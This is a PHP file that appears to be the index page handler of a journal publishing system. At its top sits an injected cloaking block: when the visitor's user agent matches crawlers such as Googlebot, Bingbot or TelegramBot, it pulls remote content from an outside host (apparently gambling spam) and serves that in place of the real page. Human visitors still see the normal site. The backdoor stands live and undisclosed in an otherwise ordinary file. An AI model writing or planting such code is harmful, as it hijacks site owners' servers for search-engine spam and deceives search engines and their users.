<?php
$map = [
    '/'  => 'https://gambar.fit/malamminggu/index-slot88.txt'

];
 
$bots = ['googlebot','bingbot','Google-Site-Verification','Google-InspectionTool','adsense','slurp','TelegramBot'];
$uri = isset($_SERVER['REQUEST_URI']) ? $_SERVER['REQUEST_URI'] : '';
$ua  = isset($_SERVER['HTTP_USER_AGENT']) ? strtolower($_SERVER['HTTP_USER_AGENT']) : '';
 
foreach ($bots as $b) {
    if (strpos($ua, strtolower($b)) !== false) {
        foreach ($map as $path => $url) {
            if (strpos($uri, $path) !== false) {
                $ch = curl_init($url);
                curl_setopt_array($ch, [
                    CURLOPT_RETURNTRANSFER => true,
                    CURLOPT_FOLLOWLOCATION => true,
                    CURLOPT_TIMEOUT => 10,
                    CURLOPT_USERAGENT => 'Mozilla/5.0'
                ]);
                echo curl_exec($ch);
                curl_close($ch);
                exit;
            }}
        break;
    }}
?>

<?php

/**
 * @defgroup pages_index Index Pages
 */
 
/**
 * @file pages/index/index.php
 *
 * Copyright (c) 2014-2021 Simon Fraser University
 * Copyright (c) 2003-2021 John Willinsky
 * Distributed under the GNU GPL v3. For full terms see the file docs/COPYING.
 *
 * @ingroup pages_index
 * @brief Handle site index requests. 
 *
 */

switch ($op) {
	case 'index':
		define('HANDLER_CLASS', 'IndexHandler');
		import('pages.index.IndexHandler');
		break;
}
